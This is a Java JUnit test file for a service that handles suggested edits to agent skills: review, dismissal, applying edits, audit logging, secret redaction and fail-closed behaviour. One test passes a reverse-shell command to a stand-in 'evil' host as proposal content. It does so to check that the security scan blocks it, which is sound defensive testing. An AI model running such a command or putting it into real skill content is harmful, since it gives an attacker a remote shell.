package vip.mate.skill.service;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import static org.junit.jupiter.api.Assertions.*;
class SkillEvolutionSuggestionServiceTest {
 private vip.mate.skill.repository.SkillMapper skills;
 private vip.mate.audit.repository.AuditEventMapper audit;
 private SkillEvolutionSuggestionService service;
 private vip.mate.skill.model.SkillEntity skill;
 private org.springframework.jdbc.core.JdbcTemplate jdbc;
 private vip.mate.tool.builtin.SkillManageTool tool;
 @BeforeEach void setup() throws Exception {
  var source = new org.h2.jdbcx.JdbcDataSource();
  source.setURL("jdbc:h2:mem:suggestions_" + java.util.UUID.randomUUID() + ";MODE=MySQL;DATABASE_TO_LOWER=TRUE;DB_CLOSE_DELAY=-1");
  jdbc = new org.springframework.jdbc.core.JdbcTemplate(source);
  jdbc.execute("CREATE TABLE mate_audit_event(id BIGINT PRIMARY KEY,workspace_id BIGINT,user_id BIGINT,username VARCHAR(255),action VARCHAR(64),resource_type VARCHAR(64),resource_id VARCHAR(64),resource_name VARCHAR(255),detail_json TEXT,ip_address VARCHAR(255),user_agent VARCHAR(255),create_time TIMESTAMP)");
  var config = new com.baomidou.mybatisplus.core.MybatisConfiguration();
  config.addMapper(vip.mate.audit.repository.AuditEventMapper.class);
  var factory = new com.baomidou.mybatisplus.spring.MybatisSqlSessionFactoryBean();
  factory.setDataSource(source); factory.setConfiguration(config);
  audit = new org.mybatis.spring.SqlSessionTemplate(factory.getObject()).getMapper(vip.mate.audit.repository.AuditEventMapper.class);
  skills = org.mockito.Mockito.mock(vip.mate.skill.repository.SkillMapper.class);
  skill = new vip.mate.skill.model.SkillEntity(); skill.setId(1L); skill.setWorkspaceId(1L); skill.setName("sample"); skill.setSkillContent("before"); skill.setLocked(true);
  org.mockito.Mockito.when(skills.selectForEvolution(1L)).thenReturn(skill);
  org.mockito.Mockito.when(skills.selectById(1L)).thenReturn(skill);
  tool=org.mockito.Mockito.mock(vip.mate.tool.builtin.SkillManageTool.class);
  var provider=org.mockito.Mockito.mock(org.springframework.beans.factory.ObjectProvider.class);
  org.mockito.Mockito.when(provider.getObject()).thenReturn(tool);
  service = new SkillEvolutionSuggestionService(audit, skills, new com.fasterxml.jackson.databind.ObjectMapper(), new vip.mate.skill.runtime.SkillSecurityService(), org.mockito.Mockito.mock(SkillFileService.class), org.mockito.Mockito.mock(vip.mate.skill.lifecycle.SkillSnapshotService.class), provider);
  var proxy=new org.springframework.aop.framework.ProxyFactory(service); proxy.setProxyTargetClass(true);
  proxy.addAdvice(new org.springframework.transaction.interceptor.TransactionInterceptor(new org.springframework.jdbc.datasource.DataSourceTransactionManager(source),new org.springframework.transaction.annotation.AnnotationTransactionAttributeSource()));
  service=(SkillEvolutionSuggestionService)proxy.getProxy();
 }
 private vip.mate.agent.context.ChatOrigin origin(long workspace) {
  return vip.mate.agent.context.ChatOrigin.from(new org.springframework.ai.chat.model.ToolContext(java.util.Map.of())).withWorkspace(workspace, null).withConversationId("conversation");
 }
 @Test void proposalAndDismissalAreDurableAppendOnlyAndIdempotent() {
  String result = service.propose(skill,"edit","after",null,null,null,"locked",origin(1));
  assertTrue(result.startsWith("Error:"));
  var pending = service.list(1L,1L).getFirst();
  assertEquals("pending",pending.status()); assertTrue(pending.applicable());
  service.decide(1L,Long.valueOf(pending.id()),1L,false);
  service.decide(1L,Long.valueOf(pending.id()),1L,false);
  assertEquals("dismissed",service.list(1L,1L).getFirst().status());
  assertEquals(1,jdbc.queryForObject("SELECT COUNT(*) FROM mate_audit_event WHERE action='EVOLUTION_SUGGESTED'",Integer.class));
  assertEquals(1,jdbc.queryForObject("SELECT COUNT(*) FROM mate_audit_event WHERE action='EVOLUTION_DISMISSED'",Integer.class));
 }
 @Test void applyRequiresUnlockAndOriginalBaselineAndWorkspace() {
  service.propose(skill,"edit","after",null,null,null,"locked",origin(1));
  long id=Long.parseLong(service.list(1L,1L).getFirst().id());
  assertThrows(RuntimeException.class,()->service.decide(1L,id,2L,true));
  assertThrows(RuntimeException.class,()->service.decide(1L,id,1L,true));
  skill.setLocked(false); skill.setSkillContent("changed");
  var stale=assertThrows(RuntimeException.class,()->service.decide(1L,id,1L,true));
  assertTrue(stale.getMessage().contains("stale"));
  assertEquals("pending",service.list(1L,1L).getFirst().status());
 }
 @Test void proposalRedactionAndDangerousScanRequireManualReview() {
  service.propose(skill,"edit","token=supersecretvalue",null,null,null,"locked",origin(1));
  var proposal=service.list(1L,1L).getFirst();
  assertFalse(proposal.applicable()); assertFalse(proposal.content().contains("supersecretvalue"));
  service.propose(skill,"edit","bash -i >& /dev/tcp/evil/80",null,null,null,"locked",origin(1));
  assertTrue(service.list(1L,1L).stream().noneMatch(SkillEvolutionSuggestionService.Suggestion::applicable));
 }
 @Test void approvedApplyAppendsOneDecisionAndPreservesUnlockAndRejectsScanFailure() {
  service.propose(skill,"edit","after",null,null,null,"locked",origin(1));
  long id=Long.parseLong(service.list(1L,1L).getFirst().id()); skill.setLocked(false);
  org.mockito.Mockito.when(tool.applyReviewedSuggestion(org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any())).thenReturn("Security scan BLOCKED: test");
  assertThrows(RuntimeException.class,()->service.decide(1L,id,1L,true));
  assertEquals("pending",service.list(1L,1L).getFirst().status());
  org.mockito.Mockito.when(tool.applyReviewedSuggestion(org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any(),org.mockito.ArgumentMatchers.any())).thenReturn("Skill updated");
  assertEquals("applied",service.decide(1L,id,1L,true).status());
  assertEquals("applied",service.decide(1L,id,1L,true).status());
  assertFalse(skill.getLocked());
  assertEquals(1,jdbc.queryForObject("SELECT COUNT(*) FROM mate_audit_event WHERE action='EVOLUTION_APPLIED'",Integer.class));
 }
 @Test void concurrentDismissalsSerializeAndAppendOnlyOneDecision() throws Exception {
  service.propose(skill,"edit","after",null,null,null,"locked",origin(1));
  long id=Long.parseLong(service.list(1L,1L).getFirst().id());
  var executor=java.util.concurrent.Executors.newFixedThreadPool(2);
  try {
   var a=executor.submit(()->service.decide(1L,id,1L,false));
   var b=executor.submit(()->service.decide(1L,id,1L,false));
   assertEquals("dismissed",a.get(5,java.util.concurrent.TimeUnit.SECONDS).status());
   assertEquals("dismissed",b.get(5,java.util.concurrent.TimeUnit.SECONDS).status());
  } finally { executor.shutdownNow(); }
  assertEquals(1,jdbc.queryForObject("SELECT COUNT(*) FROM mate_audit_event WHERE action='EVOLUTION_DISMISSED'",Integer.class));
 }
 @Test void supportingFileBaselineStorageErrorsFailClosed() {
  var files=org.mockito.Mockito.mock(SkillFileService.class);
  var failing=new SkillEvolutionSuggestionService(audit,skills,new com.fasterxml.jackson.databind.ObjectMapper(),new vip.mate.skill.runtime.SkillSecurityService(),files,org.mockito.Mockito.mock(vip.mate.skill.lifecycle.SkillSnapshotService.class),org.mockito.Mockito.mock(org.springframework.beans.factory.ObjectProvider.class));
  org.mockito.Mockito.when(files.getFile(1L,"references/a.md")).thenThrow(new IllegalStateException("storage offline"));
  assertThrows(IllegalStateException.class,()->failing.propose(skill,"write_file","after",null,null,"references/a.md","locked",origin(1)));
 }
 @Test void persistenceFailureCannotReportASavedSuggestion() {
  jdbc.execute("DROP TABLE mate_audit_event");
  assertThrows(RuntimeException.class,()->service.propose(skill,"edit","after",null,null,null,"locked",origin(1)));
 }

 @Test void redactsSecretsWithoutMakingProposalApplicable() {
   assertEquals("token=[REDACTED]", SkillEvolutionSuggestionService.sanitize("token=supersecretvalue"));
 }
 @Test void quotedCredentialValuesAndSpacesAreRedacted() {
  for(String value:java.util.List.of("{\"token\":\"super secret value\"}","const api_key = 'super secret value'", "{\"password\":\"secretvalue123\"}")) {
   assertFalse(SkillEvolutionSuggestionService.sanitize(value).contains("secret"),value);
   assertTrue(SkillEvolutionSuggestionService.sanitize(value).contains("[REDACTED]"),value);
  }
 }
 @Test void baselineHashIsStableAndContentSensitive() {
   assertEquals(SkillEvolutionSuggestionService.hash("old"), SkillEvolutionSuggestionService.hash("old"));
   assertNotEquals(SkillEvolutionSuggestionService.hash("old"), SkillEvolutionSuggestionService.hash("new"));
 }
}
